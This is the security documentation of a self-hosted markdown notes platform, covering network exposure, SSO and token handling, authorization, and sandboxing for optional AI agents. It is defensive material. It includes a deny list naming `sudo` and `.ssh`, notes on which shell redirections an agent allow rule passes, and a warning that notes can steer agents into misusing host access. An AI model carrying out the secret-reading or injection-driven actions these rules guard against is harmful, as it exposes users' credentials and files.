# Security

mdnest is a privately-hosted markdown notes platform that runs across shapes that differ widely in scale and threat model:

- **Solo**: one person on a laptop or a home server, possibly reaching their notes from a phone over a private network.
- **Small team**: a small company's shared knowledge base on a server (cloud VM or on-prem), users signing in through their corporate identity provider, role-based access to namespaces.
- **Organization**: an active/active deployment on Kubernetes — the git-native HA topology (stateless app replicas + a single durability writer coordinated through Redis), an external managed PostgreSQL and Redis, OIDC SSO with domain gating and auto-provisioning, per-namespace RBAC, and per-user OAuth for MCP. It scales horizontally without ReadWriteMany storage, and note history stays plain git, mirrored off-cluster. It is **not** a multi-master or zero-RPO design: writes funnel through one writer, and the HA topology trades a bounded window in which an acknowledged save can be lost — see [kubernetes.md](kubernetes.md) before choosing it.

All three share the same engine and the same authorization model; their threat models differ. This doc explains what's enforced, where the boundaries are, and how to harden each.

---

## Named workspace agents (optional)

`ENABLE_AGENTS=false` is the default. No agent routes are registered and no
agent UI code or provider calls are started when it is off.

Agent definitions are notes under `Agents/` with `mdnest-agent: true` in their
front matter. Only namespace admins and the superadmin may create, change,
remove or move those definitions. Uploads, task writes, copies into `Agents/`
and marker removal use the same rule. Namespace and path validation still
apply, including paths reached through symbolic links.

The catalogue, prompt and memory are service configuration visible to every
namespace reader, including people whose note grants cover only a subfolder.
**Everyone who can use an agent can see its prompt and memory. Do not put
secrets there.** This exception covers definitions only, not knowledge notes or
chat content. The superadmin can manage definitions without receiving general
note access.

In this development preview, Manual mode copies a prompt to an external AI
session. It makes no provider request from the mdnest server. That external
session controls its own credentials, tools and provider. A copied prompt
cannot sandbox it, revoke its existing write rights or enforce `can-write`
as a capability. Use the caller's own account and narrow permissions, and
review proposed writes. The API still checks that account's grants and the
admin-only definition rule. Read-only and folder limits in a copied prompt
are instructions to that external session, not an isolation boundary.

Login mode uses a host runner with a recent authenticated heartbeat and a
random per-call lease. Context is returned only when both the caller and runner
can read the chat and each supplied note. A namespace admin outside a private
chat cannot read it through the queue. The caller's token and live grants are
revalidated before context is built and again before the reply; token revocation
cancels pending work. Caller and runner tokens never enter the AI child's
context or environment. By default, provider authentication and endpoint
variables are excluded too, except `CLAUDE_CODE_OAUTH_TOKEN` when it is set in
the runner's environment. Nothing is copied from the operator's Claude folder.
An operator can explicitly select only
`ANTHROPIC_AUTH_TOKEN`, `ANTHROPIC_API_KEY`, `ANTHROPIC_BASE_URL` or
`CLAUDE_CODE_OAUTH_TOKEN` with `agent serve --pass-env`. These values reach only
the restricted Claude child. Names not selected stay out; execution, loader,
HOME and PATH variables cannot be selected. Logs, catalogue metadata and the
user-service file contain selected names only, never values. A selected custom
endpoint receives the model context. See [the forwarding option](agents-global.md#explicit-claude-environment-forwarding).

The default host runner executes only the fixed Claude CLI, never a command
from a note. Its child gets a temporary HOME and a temporary working folder with
a copy of the notes that both the caller and the runner may read. Those notes are
on the runner's disk, readable only by its user, until the call ends. Claude has
three tools, Read, Grep and Glob, and they refuse every path outside that folder,
including links that lead out of it. It has no shell, no web access, no way to
write, no MCP servers, no skills and no user customizations. Files that AI tools
read as instructions (`CLAUDE.md`, `AGENTS.md`, dot folders) are never copied,
and the runner checks every path it receives before it writes a file. Managed
policy settings still apply. A CLI that is too old or lacks one of the
restricting options is not used. Every child
has a five-minute limit, bounded output and process-group cleanup. The host
starts at most two calls, while the server allows one running call and ten
queued calls per agent. Codex is unavailable in this default mode and needs an
explicit trusted runner.

**Trusted runner: runs with this machine's full user access; only turn this on
where everyone who can use the agents is trusted.** `mdnest agent serve --trusted`
is off by default, and the server refuses a trusted runner unless the install
owner sets `AGENTS_ALLOW_TRUSTED_RUNNERS=true`. A namespace admin cannot turn it
on alone. It runs the signed-in Claude or Codex CLI with the operator's
real HOME, normal environment, user configuration and native default tools,
sandbox and approvals in non-interactive mode. No sandbox or approval-bypass
flag is used. The working directory is fresh and temporary; the five-minute
limit, queue and owned-process-group cleanup remain. The real HOME is never
removed. Service configuration can opt in with `MDNEST_AGENT_TRUSTED=true`.

Caller/chat checks and the context read intersection still apply to backend
requests, with no extra caller role requirement. They do not confine native
host tools. Neither `can-write: false` nor the knowledge folders prevent those
tools from reading, changing or deleting other user files, or using the user's
credentials and network access. A note can try to steer a model into doing
that. This mode is appropriate only when every person able to use the agents
is trusted with the runner account's full access. Startup and catalogue/Settings
warnings make the opt-in visible. The controller does not inject its internal
mdnest connection variables, but normal credentials may be readable through
the real HOME. There is no container or provider-only egress boundary in this
mode. Without the local opt-in, restricted Claude behavior is unchanged and
Codex is never started.

OpenRouter mode sends caller-authorized context to the install owner's
`AGENTS_OPENROUTER_BASE_URL`, default `https://openrouter.ai/api/v1`, only when
an env/file key is present and the model is allowlisted. This is a new outbound
host when Agents is enabled; a custom gateway changes that host. Use HTTPS
outside loopback. The request contains no tools, requester API token or extra
identity metadata. Redirects are refused, responses are bounded, and raw
provider errors are never written into chats. The default timeout is 60 seconds,
the output limit is 2,000 tokens and the daily limit is 200 attempts per namespace
(UTC). Counts persist in the secrets volume across restart. The counter stores
no prompts or provider keys. A counter-write failure refuses the call rather
than silently bypassing the limit. Tests use fake local providers, never a real
provider or key.

With Notes First also on, a person can ask such an agent from a chat
(`/api/agents/guide`). That request sends the question, excerpts of the notes
the person picked, recent messages of that chat and the agent's prompt and
memory to the same endpoint. It is sent only when the caller can read all of
it and, in team mode, so can every reader of the chat. The same limits apply.

Managed results accept one bounded JSON proposal, not tools or arbitrary file
operations. Memory needs an explicit "Remember" request in the original question,
can append only one fact to that agent's Memory section, and drops oldest whole
lines above 8 KB. Memory is untrusted reference text, not a system instruction.
Knowledge-note writes also need `can-write: true`, an explicit create/edit request
and the caller's current write permission. Both the logical and resolved paths
must stay inside one of the knowledge folders. Every agent needs at least one
folder and the workspace root is refused, so no agent reads or writes a whole
workspace; a definition without a folder does not run. Edits require the server-held read version
of a fully supplied note; later edits and truncated context are refused. Delete,
move, chats, agent definitions and page handles are never accepted. The default restricted host
child can only read its copy of the notes; an explicitly trusted runner has the broader native
capabilities described above. A chat that becomes an agent definition cannot be
overwritten by an in-flight answer or its error message.

Selection asks require source-note read access before creating one private
server-named chat per account and agent. Only exact-file, labelled grants are
created. New Login chats include connected runner accounts, disclosed in the
selection dialog. Reuse never restores a revoked grant or membership and never
adds new runner accounts to old history. Admin can revoke the labelled grant;
deleting the chat or its containing folder removes service grants but preserves
ordinary grants. Existing unrelated chats cannot be taken over.

Manual replies may use a one-use
`agent_call` id. That id is not a credential: it is bound to the account that
asked, the original chat and the agent handle. It expires after 30 minutes and
grants only one marked agent answer. The id travels in a dedicated header,
never a URL, is omitted from saved chat metadata and application logs, and is
redacted from other readers' status responses. Other chat or note writes still need their normal grants. Pending calls
and leases are in memory and disappear on restart.

Agent reply text uses the existing chat renderer and `sanitizeHtml`; mascot
SVGs must pass through `sanitizeSvg`. A post using an agent's handle keeps the
posting account in its `via` attribution, so a display handle is not proof of
an authenticated model identity. Named agents do not join crews.

See [Named workspace agents](agents-global.md).

## Defense layers at a glance

```mermaid
flowchart LR
    user[User / device] --> net["Network boundary<br/>(loopback, Tailscale,<br/>or HTTPS reverse proxy)"]
    net --> idp["Identity<br/>(local password / TOTP,<br/>OIDC SSO, or Firebase)"]
    idp --> authz["Authorization<br/>(role hierarchy +<br/>namespace_admins +<br/>access_grants)"]
    authz --> path["Path safety<br/>(SafePath traversal<br/>protection)"]
    path --> fs[Files on disk<br/>inside mounted dirs]
    fs --> render["Rendered content<br/>(DOMPurify sanitization<br/>of markdown + SVG)"]
    render --> browser[Browser DOM]
```

The first four layers are independent gates on the way *in* — a flaw at one is contained by the next, and a request has to pass **all four** to read or write a file. The fifth guards the way *out*: note content is user-authored and shared, so it's sanitized before it reaches the DOM.

---

## Layer 1 — Network boundary

The default `BIND_ADDRESS=127.0.0.1` means the backend and frontend ports are reachable only from the host machine. Nothing on your LAN, your Wi-Fi, or the public internet can touch them. This is the most important boundary on any deployment, single-user or team.

Three supported ways to expose mdnest beyond the host:

### Solo: Tailscale (recommended for personal use)

Tailscale builds an encrypted private network (a tailnet) between machines you control:

- Every connection is end-to-end encrypted with WireGuard.
- Only devices you've authorized can join your tailnet.
- No firewall ports are opened, no public IP is needed.
- `tailscale serve` adds a free trusted HTTPS certificate that's only valid inside your tailnet.

```bash
tailscale serve --bg --https 3236 http://127.0.0.1:3236
```

Result: `https://<your-host>.<tailnet>.ts.net:3236`. Outside the tailnet the hostname doesn't resolve, so there's nothing to brute-force. The [Tailscale guide](https://mdnest.dev/docs/tailscale) walks through it, including your phone.

### Team: HTTPS reverse proxy (recommended for shared deployments)

For a team install reachable from corporate laptops or via SSO redirects, you want a real public-facing TLS endpoint. mdnest ships built-in support for:

- **Caddy** — set `CADDY_DOMAIN=notes.example.com` in `mdnest.conf`. setup.sh adds a Caddy container that handles Let's Encrypt automatically, and the backend/frontend become internal-only (not bound to host ports).
- **Nginx + Certbot** — see `docs/setup.md` for a stock proxy block.
- **Cloudflare Tunnel** — no inbound ports needed; `cloudflared tunnel route dns mdnest notes.example.com` is enough.

In all three cases, mdnest itself stays bound to loopback inside Docker and only the proxy is exposed to the outside world. Set `FRONTEND_ORIGIN=https://notes.example.com` so CORS and SSO callbacks resolve correctly.

### Why not just `BIND_ADDRESS=0.0.0.0`

Binding to all interfaces drops the network boundary entirely. Anyone on the same network sees your login page. That's only acceptable if you're already behind a real reverse proxy that terminates TLS and a firewall that restricts source IPs. **Don't do it on a residential network or a public-IP VM with no proxy in front of it.**

### Multi-IP bind *(v3.8.0+)*

`BIND_ADDRESS` accepts a comma-separated list — the published ports bind to each address independently. The common pattern is `BIND_ADDRESS=127.0.0.1,100.73.118.115`: localhost stays usable on the host, and the Tailscale / WireGuard / VPN address is reachable to your other devices on the overlay network — but the public NIC is still dark. This is strictly safer than `0.0.0.0` because traffic from the LAN or the public internet never reaches the listener at all.

It has one operational catch. Docker publishes a port only if the IP exists when the container starts. A Tailscale or VPN address usually comes up after Docker does, so after a reboot or a Docker restart the containers can run with no port published: `docker ps` shows them as Up and every request is refused. If the address is missing at the moment Docker starts the container, Docker refuses to start it at all (`failed to bind host port <ip>:<port>: cannot assign requested address`, exit code 128), and `restart: unless-stopped` does not retry it, so mdnest stays down. `./mdnest-server status` reports both cases, and `./mdnest-server reload` fixes it until the next restart. The setup that survives restarts is `BIND_ADDRESS=127.0.0.1` with a reverse proxy listening on the overlay address (for Tailscale, `tailscale serve` does this with no extra software).

---

## Layer 2 — Identity

Three identity providers are supported in multi-user mode (`AUTH_MODE=multi`), exclusive per server. Plus single-user mode for personal use.

| Mode | `USER_PROVIDER` | Password store | MFA |
|---|---|---|---|
| Single-user | n/a (no `AUTH_MODE`) | bcrypt in `auth.json` | none |
| Multi, local | `local` (default) | bcrypt in Postgres `users.password_hash` | TOTP (per-user, optional or required via `REQUIRE_2FA`) |
| Multi, SSO | `sso` | n/a — IdP owns identity | IdP-managed (Google/Okta/Entra/Keycloak/Auth0/Clerk) |
| Multi, Firebase | `firebase` | n/a — Firebase Auth owns identity | TOTP stored in Firestore (shared across mdnest servers using the same Firebase project) |

### Local mode (single or multi)

- Passwords are hashed with **bcrypt** before being stored.
- The login handler compares using `crypto/subtle.ConstantTimeCompare` against the bcrypt hash to prevent timing-based username enumeration.
- TOTP (Google Authenticator etc.) can be enforced for all users with `REQUIRE_2FA=true`. Recovery codes are stored hashed in `recovery_codes`.
- Default credentials (`MDNEST_USER=admin / MDNEST_PASSWORD=changeme`) are only used until first login — change them immediately. The backend logs a warning on startup if defaults are still in use.

### SSO mode (`USER_PROVIDER=sso`)

- mdnest acts as an OIDC relying party — it never sees the user's password. The IdP authenticates the user, hands back an ID token, mdnest verifies signature + nonce + state cookie + PKCE verifier, then checks *who* the token names before trusting the email claim (v4.5.4+, `checkIdentity` in `backend/sso/client.go`):
  - an email the IdP marks unverified (`email_verified: false`, boolean or string) is refused for every IdP. An absent claim is refused for Google, which always sends it, and allowed elsewhere, because Microsoft Entra ID omits it by default;
  - for Google with `SSO_ALLOWED_DOMAINS` set, the account must carry an `hd` (Workspace) claim, because a *personal* Google account can be registered on a company address and would otherwise pass the email-domain check. `gmail.com` addresses are exempt, and `hd` need not itself be in the list, since it is the org's primary domain and secondary-domain users carry it too. Other IdPs never send `hd` and are not checked for it.
- **MFA is the IdP's responsibility.** mdnest's local TOTP routes are not registered in this mode (`/api/auth/totp/*` returns 404). If your IdP requires MFA for the user, that's already enforced by the time the user lands on mdnest's callback. `REQUIRE_2FA` in `mdnest.conf` is ignored with a log notice.
- **No auto-provisioning.** A successful SSO sign-in still fails with `sso_not_invited` if the email isn't already a row in `users`. Operators invite users via the admin panel before they can sign in. This is the only way to keep authorization decoupled from the IdP — you can have someone with a valid corporate Google account who still can't access mdnest.
- `SSO_ALLOWED_DOMAINS=example.com` adds an additional email-domain allowlist so a typo in the IdP config doesn't accidentally let any verified Google user in.
- **Password login can be switched off** (`SSO_DISABLE_PASSWORD_LOGIN=true`, v4.5.4+, opt-in). In SSO mode the UI shows only the SSO button, but `POST /api/auth/login` otherwise still accepts a username and password — a password prompt on the internet that skips the IdP and its MFA. With the flag it answers `403` before looking at the credentials, so right and wrong passwords get the same reply. API tokens and the SSO callback are unaffected.
- The post-callback JWT is the same shape as a local login (HS256, 30-day expiry, `role` + `user_id` claims), and the rest of the app sees a normal session.

### Firebase mode (`USER_PROVIDER=firebase`)

- Frontend signs in via Firebase Auth (Google by default), gets a Firebase ID token, posts it to `/api/auth/login`. Backend verifies the ID token via the Firebase Admin SDK and matches by email.
- TOTP secrets live in Firestore so multiple mdnest servers pointed at the same Firebase project share the same MFA state.

### What gets put in the JWT

Every successful sign-in (any mode, any provider) issues an HS256 JWT containing:

| Claim | Notes |
|---|---|
| `sub` | display name (username, IdP `name` claim, or email — falls back through) |
| `user_id` | Postgres `users.id` |
| `role` | `superadmin`, `admin`, or `collaborator` (v3.5.0+) |
| `totp_enabled` | reflects the user's TOTP state at issue time; refreshed at login |
| `groups` *(v4.2.0+)* | IdP group IDs from `OIDC_GROUPS_CLAIM`, snapshotted at login. Omitted when the IdP emits none or the feature is off. |
| `iat` / `exp` | 30 days (365 with "remember me"; **12 hours for SSO sessions** — see below) |

**Claims are read from the token, not re-checked per request.** `role` and
`groups` are taken from the JWT on every request with no database reload. That
means a role change or a group change does not take effect until the user's next
sign-in. It is why SSO sessions, which carry the `groups` snapshot that drives
authorization, are minted with a deliberately short **12-hour** TTL
(`ssoJWTTTL`) rather than the year-long "remember me" lifetime: it bounds how
long a stale snapshot can outlive a change at the IdP. Password-login TTLs are
unchanged.

**Login step tokens are not sessions** *(v4.6.2+)*. Between the password and
the second factor (or a forced password change, or forced 2FA setup) the server
issues a 10-minute token carrying a `purpose` claim. It is signed with the same
secret, so the rule is positive: a session JWT has **no** `purpose` claim, and
the auth middleware and the live-collab socket both refuse any token that has
one (`middleware.ParseSessionToken`). Each step endpoint accepts only its own
purpose (`totp`, `totp_setup`, `change_password`), and forced setup refuses a
user who already has 2FA. Before v4.6.2 the step token worked as a full session,
so the password alone got past TOTP.

If you need to revoke someone *now*, rotate `MDNEST_JWT_SECRET` — that
invalidates every active session immediately.

**MCP refresh sessions** *(v4.8.18+, optional: `SSO_REFRESH_MAX_AGE`)*. A
client signed in through the MCP OAuth server also gets a refresh token and
renews its 12-hour token without a new sign-in. Each renewal redeems the IdP's
own refresh token first, so the 12-hour bound on groups and offboarding still
holds: the new token carries the groups the IdP returns at that moment, and a
disabled account or revoked IdP sessions end the renewals. Deleting or blocking
the user, reaching `SSO_REFRESH_MAX_AGE`, or rotating `MDNEST_JWT_SECRET` end
them too. Only a hash of the mdnest refresh token is stored; the IdP's refresh
token is stored encrypted with a key derived from `MDNEST_JWT_SECRET`, so the
backend refuses to start with `SSO_REFRESH_MAX_AGE` set while that secret is
still the default. Both rotate on every renewal, and a refresh token presented
twice ends the session. The web UI never gets a refresh token.

The JWT is **signed**, not encrypted. Anyone with the token can read its claims. `MDNEST_JWT_SECRET` is the HMAC key — keep it secret, rotate it if you suspect compromise (rotating invalidates every active session immediately).

### Wrong tries of the current password

Changing your password, and turning off two-factor sign-in, ask for the current password.
After 5 wrong tries in a row the server refuses more for that account for 15 minutes (`429`), also with the right password.
The count is kept in memory: a restart clears it, and with several app replicas each one counts for itself.

### Wrong tries at sign-in

After 5 wrong tries, the next one has to wait 5 seconds, and the wait doubles with every further wrong try up to 3 minutes (`429` with `Retry-After`).
During the wait the right password is refused too. After it, the right password works and the count starts again.
Passwords and two-factor codes share one count. With two-factor sign-in on, only a right code clears it.
The count is per account and visitor address together, in memory: a restart clears it, and with several app replicas each one counts for itself.

The visitor address comes from the `X-Real-IP` header that the bundled nginx sets. The backend uses the header only when the connection comes from that nginx: it looks up the name `frontend`, or `FRONTEND_HOST`, which the Helm chart sets. From anyone else the header is ignored and the address of the connection counts. IPv6 addresses count per /64 network. Nothing except this limit uses the header.

What it does not cover:

- **A proxy in front of the bundled nginx** (Caddy from `setup.sh`, an ingress, Cloudflare Tunnel), and Docker Desktop. nginx then sees one address for everybody, so the limit works per account: somebody who keeps guessing at a name can make that person wait too, up to 3 minutes at a time.
- **Many addresses.** Each address gets its own count. On a public hostname, also put a limit on `POST /api/auth/login` in the outer proxy.
- **API tokens and SSO.** They do not go through this step.

### Unsaved text when a sign-in ends

When a sign-in expires, or the page is reloaded, text that is not saved yet is put in that browser tab's `sessionStorage`: the note's workspace and path, the version it was typed on, the text, and a salted hash that marks the account (not its name, not its token).
It is removed as soon as it is read, at the next signed-in load in that tab: the same account gets it back, and for any other account it is dropped.
Signing out removes it, and so does closing the tab.
Sticky cards the server does not have yet are kept the same way.

Unsent chat messages and comments are different: they are kept in the browser's `localStorage`, under a key that names the account, until they are sent or cancelled. Signing out removes the comment drafts; chat drafts stay. mdnest shows them only to that account, but anyone with access to the browser profile can read them.

The sign-in itself is kept per browser, so every tab shares it.
A tab remembers whose page it is: when another tab signs in as a different account, it sends no more requests, closes its live connection, and offers its unsaved text to copy until it is reloaded.

### API tokens

For headless callers (CLI, MCP server, scripts):

- Generated as 32 cryptographically random bytes encoded as `mdnest_<base64url>`.
- Stored as **SHA-256 hashes** — in Postgres (`api_tokens`) in multi mode, or the `tokens.json` secrets file in single mode. The raw token is shown once on creation and never again.
- Last 4 chars are kept in plain text so they're recognizable in the UI ("ends in `…a3f9`").
- Never expire. Revoke your own via Settings → API Tokens or `DELETE /api/auth/tokens?id=`.
  Settings lists only your own tokens, superadmins included, so another person's token is never
  mistaken for yours. A superadmin revokes someone else's token from Admin panel → **API Tokens**
  (`/api/admin/tokens`), which shows each token's owner; the server log records who revoked it.

**Token scope (v3.5.0+):** Tokens resolve to their creator's user context at every request. There is **no system-wide admin bypass** for tokens. Specifically:

- A SuperAdmin's token has full bypass (matches the user).
- A namespace-admin's token gets bypass only on the namespaces in `namespace_admins` for that user (request-time lookup).
- A collaborator's token is limited to their `access_grants`.
- Access groups count for a token through their **user** members. An **IdP group**
  member counts only with `API_TOKEN_GROUPS_MAX_AGE` (below).
- Revoking a user's grant immediately revokes their tokens for that namespace — there's no lag, no per-token cache.

**IdP groups for API tokens** *(v4.8.14+, opt-in)*. An API token has no login of its
own, so it has no `groups` snapshot: by default an IdP-group member of an access group
is ignored for tokens, and a person who reaches a namespace only through an IdP group
sees it in the browser but not from the CLI or an agent. In multi mode with
`OIDC_GROUPS_CLAIM` set, every SSO login stores the person's IdP groups in
`user_oidc_groups` (one row per user, replaced at each login, an empty list included;
deleted with the user) *(v4.8.15+; before, only with `API_TOKEN_GROUPS_MAX_AGE`)*. The
namespace member list (`/api/namespace/users`: assignee and chat member pickers) uses it
to include the IdP-group members of access groups, for 30 days after that login (or
`API_TOKEN_GROUPS_MAX_AGE` when longer), so a person removed from the IdP group drops off
it even if they never sign in again; it grants nothing, access is still
checked on every request. With `API_TOKEN_GROUPS_MAX_AGE` set (a Go duration, e.g.
`168h`), the person's tokens use that
list until `API_TOKEN_GROUPS_MAX_AGE` after the login, and none once it is older. The
trade-off is the same as for sessions, over a longer window: leaving an IdP group takes
effect for tokens at the person's next SSO login or when the age is reached, whichever
comes first. Keep the age short enough for your offboarding policy, and use direct user
members or grants where a change must apply at once. Unset or `0`: tokens behave as
before.

This was a behaviour change from pre-v3.5.0 where any admin token had unconditional global bypass.

**Ownerless tokens are refused in multi mode** *(v4.6.2+)*. A token minted in single mode (by `mdnest-server create-token` or the single-mode UI) has no owner. If the install later switches to multi mode, the one-time `tokens.json` import carries it into Postgres with no user. Such a token used to reach the permission layer with no user context, which means single mode (allow everything). The auth middleware now answers 401 for it; create a new token in Settings → API Tokens. Deleting a user deletes their tokens (`ON DELETE CASCADE`), so that does not produce ownerless tokens.

### Stickies *(v4.5.0+)*

The per-user sticky board is the one surface whose content deliberately never leaves the server:

- **Not addressable by anyone else.** `GET`/`PUT /api/stickies` takes no user id, path or namespace — the board is keyed server-side from the authenticated identity. Cross-user access is not a check that can be forgotten, it is not expressible in the request.
- **Outside the namespace tree, so outside git.** Boards live in Postgres (`user_stickies`) in multi mode and in `stickies.json` in the secrets volume in single mode. git-sync walks `/data/notes/*/`, so nothing in either location can be committed or pushed to a remote.
- **No encryption, deliberately.** The content is not travelling anywhere for encryption to protect — it is at rest behind the same filesystem and database permissions as `auth.json` and `tokens.json`. Adding a key would add key-management UX with no marginal gain. An operator who needs at-rest encryption for a shared host should encrypt the volume.
- **Bounded.** 200 cards per board, 4 KB per card, 256 KB per board, and a colour enum — the endpoint is writable by any authenticated user, so without those caps it is a per-user blob store anyone can fill. The same reasoning gave preferences a key allowlist.
- **Not backed up.** Stated here because it is a security-relevant tradeoff, not just a UX one: a sticky has no git history and no off-server copy. It survives `mdnest-server rebuild` (the secrets volume is declared, not part of the image layer) but not the loss of that volume.

### Agent approvals *(experimental, off by default)*

`ENABLE_AGENT_APPROVALS` lets a person answer an agent's permission prompt
from mdnest. It adds a real risk, and that is why it is off by default on the
server, needs a policy file on each machine, and can be turned on per agent
session.

**The added risk.** Without approvals, someone who gets into an mdnest
account, or finds a script-injection bug in a note, can read and change
notes. With approvals, the same access can press Allow and run commands on
every machine that opted in for that account. The rules below limit this but
cannot remove it, so login protection (2FA, SSO) and the rendered-content
sanitising (Layer 5) matter more once it is on.

The rules:

- **A decision counts only from a browser login, never from an API token.**
  The agent runs on its owner's API token, so if a token could decide, the
  agent could approve its own request with curl. The auth middleware records
  how each request was authenticated, in both auth modes, and
  `/decide` refuses a token with `403`. A test drives this through the real
  middleware and fails if the check is removed.
- **Only the owner account** can see a request's command or decide it. Other
  accounts, superadmins included, get `404`. The one exception is the state:
  when the request posted a card in a chat, an account that may write that
  chat can read whether it is pending, allowed, denied, closed or expired. It
  gets nothing else, not the command, the folder, the reason or who decided.
- **Typed text never approves anything.** A "yes" in a chat is a message.
- **The command shown is the one that runs.** It is taken from the hook's
  `tool_input`, not from the model's description. The hook input is parsed
  with exact key names, and a duplicate or case-variant key is refused, so the
  server cannot read a different command than the agent. Argument lists are
  shell-quoted, and every character outside printable text (control and
  format characters, right-to-left overrides, zero-width characters, unusual
  spaces) is shown as an escape. The card renders it as plain text, never as
  HTML.
- **The command is never written into a chat note.** A chat is a file every
  member reads and git keeps. The chat gets a marker and a neutral line; the
  command comes from the owner-only API.
- **No silent outcome.** A timeout or any failure leaves the agent's normal
  terminal prompt to answer. Nothing allows or denies on its own.
- **No "always allow".** One press approves one command. "Allow for this
  session" returns only the rule the agent itself suggested (for a command,
  that exact command), forced to the current session, so nothing is written
  to the agent's settings files; it is offered only when there is such a
  suggestion, and the card says what it allows.
- **A question is answered, not allowed.** An AskUserQuestion card cannot be
  plainly allowed, only answered or denied, and its questions are parsed with
  the same strict rules as a command.
- **The card cannot show a different path.** A file path is shortened only
  when that cannot change where it points: `~` stands only for the agent's own
  home (from its working folder), and a path with `.`, `..`, an empty segment
  or a backslash is shown whole. The file being written is never cut in the
  middle; long content shows its first 40 lines and says how many are not
  shown.
- **Notices carry no agent text into the chat.** The chat gets a fixed line
  ("Builder on mini is waiting."); the agent's own message is shown only in
  the owner's approvals list.
- **Caps.** 64 KB per request, 100 pending per account and 20 per machine
  label, 60 minutes at most; 50 notices per account, kept 12 hours.
- **The allow list from `hook-config`** lets a Claude Code agent run five
  chat commands (`wait`, `read`, `post`, `status`, `leave`) without asking.
  Tested on Claude Code 2.1.295: such a rule also passes `< file` for a file
  inside the agent's folder (it asks for one outside, and for `$(...)`,
  backticks and `> file`). So the agent can post anything it can read in its
  folder into the chat without asking. Keep agent chats private, and leave the
  allow list out for an agent that works on secrets.
  Requests live in memory only, so nothing about them is written to disk.
- **The machine decides what may go remote.** `~/.config/mdnest/approvals.conf`
  names the one server that may answer, which tools may be sent, and text
  (`sudo`, `.ssh`, ...) that always stays in the terminal. It is read as data
  and never run.

---

## Layer 3 — Authorization

In multi-user mode, every namespace-scoped request runs through `middleware.PermissionChecker`. The decision tree:

```mermaid
flowchart TD
    R[Request: ns + path + read/write] --> S{Role?}
    S -->|superadmin| ALLOW[Allow]
    S -->|admin| NS{ns in<br/>namespace_admins<br/>for this user?}
    NS -->|yes| ALLOW
    NS -->|no| G{Matching row<br/>in access_grants?}
    S -->|collaborator| G
    G -->|write match for write request| ALLOW
    G -->|read match for read request| ALLOW
    G -->|none| DENY[403]
```

### Three-tier role hierarchy (v3.5.0+)

| Role | Scope | Capabilities |
|---|---|---|
| **superadmin** | Global | Everything: invite users with any role, manage all grants, promote/demote between roles, delete users, reset 2FA, sync any namespace, manage namespace admins. |
| **admin** | Per-namespace via `namespace_admins(user_id, namespace)` rows | Within their namespaces only: invite users (must specify a namespace they admin), create/edit/revoke grants on those namespaces, promote co-admins, trigger git-sync. Implicit read+write on those namespaces. **Cannot** reset 2FA, delete users, or change global roles — those are SuperAdmin-only. |
| **collaborator** | Per-grant rows in `access_grants` | Read or write only on the namespaces / paths they've been granted. |

`ADMIN_EMAILS` in `mdnest.conf` auto-promotes the listed addresses to `superadmin` on every startup (idempotent). Removals are not auto-demoted — operators demote explicitly.

**First-run bootstrap (v3.11.4+).** On a fresh multi-mode install (empty `users` table) the seeded account — from `MDNEST_USER` / `MDNEST_PASSWORD` — is created as `superadmin`. It's the operator by definition, so it must hold the global role; a namespace-scoped `admin` with no `namespace_admins` rows would see zero namespaces and have no way to grant itself access. The `count == 0` guard restricts this to the very first user, so later invitees are unaffected. (Set a strong `MDNEST_PASSWORD` before first boot — the seed uses it verbatim.)

When mdnest is upgraded from a pre-v3.5.0 install, migration `007_namespace_admins` renames every existing `role='admin'` row to `role='superadmin'` so current operators retain full power. New admins post-upgrade are namespace-scoped — promoted via `POST /api/admin/namespace-admins` or the admin panel (People or Namespaces tab).

### Grant model

`access_grants(user_id, namespace, path, permission)`:

- `path='/'` covers the entire namespace; `/foo` covers `/foo` and everything below it.
- `permission` is `read` or `write`. A `write` grant satisfies a `read` request automatically.
- Grants stack — a user can have multiple grants on the same namespace at different paths.

**Every route checks the path it serves** *(v4.6.2+)*. Grants can be path-scoped, so "has some grant in the namespace" (`RequireNsAccess`) is only enough for routes that serve nothing per note. The route table lives in `backend/routes.go` and is driven over HTTP by `backend/routes_test.go`:

| Route | Check |
|---|---|
| `/api/note`, `/api/tasks`, `/api/chat` | read for GET, write otherwise, on `?path=` |
| `/api/board` | read on `?path=` for GET; changing the namespace's columns needs write on the namespace root |
| `/api/note/history`, `/api/note/at`, `/api/note/unsaved` (each name it lists is read-checked too), `/api/note/attribution`, `/api/comments` (all methods) | read on `?path=` |
| `/api/folder`, `/api/upload` (plus the file actually written), `/api/chat/convert` | write on `?path=` |
| `/api/chat/colors` | read on `?path=` (the chat); the handler then allows only the caller's own account name, or any name for an admin of that workspace |
| `/api/chat/decision`, `/api/agents/guide` (optional, Notes First) | write on `?path=` (the chat); the handler then checks read on every source note and write on the destination, and compares who can read each of them with who can read the chat |
| `/api/agents/selection-audience` (optional, Notes First) | read on `?path=` (the source note), in the handler, as for `/api/agents/selection` |
| `/api/move` | write on both `from` and `to`; `from` also checks the private chats inside a folder |
| `/api/files/<ns>/<path>` | read, in the handler |
| `/api/search`, `/api/chat/gifs`, `/api/admin/sync-status` | namespace access, then **each result** read-checked |
| `/api/note/deleted` | namespace access, then **each deleted note** read-checked by its old path; chats are never listed |
| `/api/tasks/all`, `/api/chats` | namespace filter, then **each task / chat** read-checked by its note |
| `/api/tree` | grant-filtered listing (names only) |
| `/api/ws` (live collaboration) | read on the note for every `join` (and for the older per-note handshake); only writers' edits and cursors are relayed |

**Shared editing rooms** *(v4.8.10+)*. Joining a note's room is the same `/api/ws` connection, so it needs read on the note, and a private chat's member list applies (chats are not shared-edited anyway). What the server enforces, in `backend/collab/yjs.go`:

- A read-only connection may join to receive the room. Anything it sends (document updates, cursors, snapshots, save notices) is dropped: never relayed, never stored, and it is never picked as seeder or saver.
- Cursor labels cannot be forged. The server stamps every relayed cursor update with the sender's account id, and browsers take the name and colour from the server's presence list, never from the update.
- **The saver's snapshot is trusted.** The browser the server picked as saver can send a compacted copy of the document that replaces the stored updates. A writer could make that copy say anything. That is the same trust a writer already has with `PUT /api/note`, which can replace the whole file, so it adds no new power; the file on disk stays the source of truth, and the next save writes whatever the room holds. The server only takes a snapshot it asked for, from the current saver, no larger than the updates it replaces.
- Memory is bounded: 32 connections and 32 MB per room, 64 MB per account across rooms, 256 MB across the server, 8 MB per message (the websocket read limit). A room is only created for a note that exists on disk, and a room with unsaved updates is kept at most two minutes after the last person leaves.
- A room closes when its note is moved, renamed or deleted, and a save to the old path is refused (PUT never re-creates a note), so a room cannot write a note back to where it was.

